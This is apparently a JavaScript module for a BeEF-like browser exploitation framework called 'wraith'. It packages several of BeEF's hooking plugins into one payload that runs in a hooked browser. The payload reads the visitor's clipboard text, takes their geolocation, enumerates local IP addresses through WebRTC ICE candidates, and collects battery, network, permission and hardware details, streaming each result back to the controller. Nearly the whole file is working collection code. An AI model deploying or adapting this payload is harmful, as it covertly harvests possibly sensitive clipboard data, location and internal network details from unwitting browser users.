// Device & Network module ---------------------------------------------------
// MODERN gap-fill. BeEF shipped these as ~5 separate plugins (get_geo,
// get_clipboard, get_localip, battery, get_notifications) — five buttons,
// five result boxes, 2013 code. This is one report: every probe fires,
// answers stream back as they land, and each gap is reported with its
// permission/availability reason, because the gate IS the lesson:
//
//   geo        — Geolocation (permission prompt)
//   clipboard  — Permissions-API state + readText if already granted
//   web rtc    — local IP enumeration via ICE candidates (the 2026 form of
//                BeEF's get_localip; no Flash, no WebRTC-shield needed)
//   netinfo    — Network Information API: effectiveType / downlink / rtt
//   battery    — Battery Status API (absent in Safari)
//   permits    — every relevant Permissions API state in one table
//   hardware   — cores, memory, platform, touch, UA-CH mobile/model
module.exports = {
  id: 'device',
  label: 'Device & Network',
  blurb: 'geo · clipboard · WebRTC IPs · netinfo · battery · permissions',
  kind: 'task',

  run: `
  function rep(o){ wraith.report(o); }
  function sec(title, pairs){
    rep({ kind:'section', title: title, kv: pairs.map(function(p){ return { k: p[0], v: String(p[1] == null ? '—' : p[1]) }; }) });
  }
  function info(t){ rep({ kind:'info', text: t }); }

  // ---- geo ----------------------------------------------------------------
  (function(){
    if (!navigator.geolocation) { info('geolocation: API absent'); return; }
    navigator.geolocation.getCurrentPosition(function(pos){
      var age = Math.round((Date.now() - pos.timestamp) / 1000);
      sec('Geolocation', [
        ['lat, lng', pos.coords.latitude.toFixed(5) + ', ' + pos.coords.longitude.toFixed(5)],
        ['accuracy', '±' + Math.round(pos.coords.accuracy) + ' m'],
        ['altitude', pos.coords.altitude != null ? Math.round(pos.coords.altitude) + ' m' : '—'],
        ['fix age', age + 's']
      ]);
    }, function(err){
      var why = { 1: 'permission denied (the prompt was dismissed or blocked)', 2: 'position unavailable', 3: 'timeout (8s)' }[err.code] || err.code;
      info('geolocation: ' + why);
    }, { enableHighAccuracy: false, timeout: 8000, maximumAge: 60000 });
  })();

  // ---- clipboard --------------------------------------------------------------
  (function(){
    if (!navigator.clipboard || !navigator.clipboard.readText) { info('clipboard: readText API absent (insecure context)'); return; }
    var perm = 'n/a';
    if (navigator.permissions && navigator.permissions.query) {
      navigator.permissions.query({ name: 'clipboard-read' }).then(function(p){ perm = p.state; }, function(){ perm = 'query unsupported'; });
    }
    navigator.clipboard.readText().then(function(t){
      sec('Clipboard', [
        ['permission state', perm],
        ['text (' + t.length + ' chars)', t ? t.slice(0, 400) + (t.length > 400 ? '…' : '') : '(empty)']
      ]);
    }).catch(function(e){
      info('clipboard: ' + e + (perm === 'granted' ? '' : ' — readText prompts on first use; grant once to make this silent'));
    });
  })();

  // ---- WebRTC local IP enumeration ---------------------------------------------
  // The 2026 successor to BeEF's get_localip: open an RTCPeerConnection, let it
  // gather ICE candidates for a couple of seconds, harvest every IPv4. mDNS
  // (.local) hostnames prove WebRTC is unshielded; concrete IPs prove the NAT.
  (function(){
    if (!window.RTCPeerConnection) { info('WebRTC: RTCPeerConnection absent'); return; }
    var found = {}; var hostnames = [];
    try {
      var pc = new RTCPeerConnection({ iceServers: [] });
      pc.createDataChannel('wraith');
      var stop = false;
      function harvest(sdp){
        (sdp || '').split('\\n').forEach(function(line){
          var m;
          if ((m = line.match(/([0-9]{1,3}(?:\\.[0-9]{1,3}){3})/g))) m.forEach(function(ip){ found[ip] = true; });
          if ((m = line.match(/([a-f0-9-]{32})\\.local/))) m.forEach(function(h){ hostnames.push(h); });
        });
      }
      pc.onicecandidate = function(e){ if (e.candidate) harvest(e.candidate.candidate); if (stop) return; };
      pc.onicegatheringstatechange = function(){
        if (pc.iceGatheringState === 'complete' || stop) {
          stop = true;
          try { pc.close(); } catch(e) {}
          var ips = Object.keys(found);
          if (ips.length) sec('WebRTC — local IPs (' + ips.length + ')', ips.map(function(ip){
            return { k: ip, v: (ip.indexOf('127.0.') === 0) ? 'loopback' : ((ip.indexOf('169.254.') === 0) ? 'link-local' : 'private/NAT') };
          }));
          else info('WebRTC: no IP candidates gathered (ICE disabled or gather window too short)');
          if (hostnames.length) info('WebRTC mDNS: .local candidate hostnames present — WebRTC is NOT shielded here');
        }
      };
      pc.createOffer().then(function(offer){
        harvest(offer.sdp);
        return pc.setLocalDescription(offer);
      }).catch(function(e){ info('WebRTC: ' + e); stop = true; });
      setTimeout(function(){ if (!stop) { stop = true; try { pc.close(); } catch(e){} } }, 3000);
    } catch (e) { info('WebRTC: ' + e); }
  })();

  // ---- Network Information ---------------------------------------------------------
  (function(){
    var c = navigator.connection;
    if (c) {
      sec('Network Information', [
        ['effectiveType', c.effectiveType || '— (Chrome/Edge only; Firefox no)'],
        ['downlink', c.downlink != null ? c.downlink + ' Mbps' : '—'],
        ['rtt', c.rtt != null ? c.rtt + ' ms' : '—'],
        ['type', c.type || '—'],
        ['saveData', c.saveData ? 'ON' : 'off'],
        ['onLine', navigator.onLine ? 'yes' : 'no (offline mode)']
      ]);
    } else {
      info('no Network Information API: onLine=' + navigator.onLine + ' is all this engine exposes (Firefox/Safari)');
    }
  })();

  // ---- battery -----------------------------------------------------------------------
  (function(){
    if (navigator.getBattery) {
      navigator.getBattery().then(function(b){
        sec('Battery', [
          ['level', Math.round(b.level * 100) + '%'],
          ['charging', b.charging ? 'yes' : 'no'],
          ['charging time', b.chargingTime === Infinity ? '—' : Math.round(b.chargingTime / 60) + ' min'],
          ['discharge time', b.dischargingTime === Infinity ? '—' : Math.round(b.dischargingTime / 60) + ' min']
        ]);
      }).catch(function(e){ info('battery: ' + e); });
    } else {
      info('battery: API absent (Safari/Firefox)');
    }
  })();

  // ---- permission states ------------------------------------------------------------------
  (function(){
    if (!navigator.permissions || !navigator.permissions.query) { info('permissions API absent'); return; }
    var NAMES = ['notifications', 'geolocation', 'camera', 'microphone', 'clipboard-read', 'persistent-storage'];
    var rows = []; var pending = NAMES.length;
    NAMES.forEach(function(name){
      navigator.permissions.query({ name: name }).then(function(p){
        rows.push([name, p.state]);
        if (--pending === 0) rep({ kind:'table', title: 'Permission states', cols: ['name', 'state'], rows: rows });
      }, function(){
        rows.push([name, 'unsupported']);
        if (--pending === 0) rep({ kind:'table', title: 'Permission states', cols: ['name', 'state'], rows: rows });
      });
    });
  })();

  // ---- hardware -----------------------------------------------------------------------------
  (function(){
    var pairs = [
      ['platform', navigator.platform || '—'],
      ['cores', navigator.hardwareConcurrency || '—'],
      ['memory', navigator.deviceMemory != null ? navigator.deviceMemory + ' GB (capped at 4)' : '— (not exposed)'],
      ['touch points', navigator.maxTouchPoints || 0],
      ['UA-CH mobile', (navigator.userAgentData && navigator.userAgentData.mobile) ? 'yes' : 'no / n/a'],
      ['UA-CH model', (navigator.userAgentData && navigator.userAgentData.model) || '—']
    ];
    sec('Hardware', pairs.map(function(p){ return { k: p[0], v: String(p[1]) }; }));
    wraith.done({ task: 'device' });
  })();
  `
};
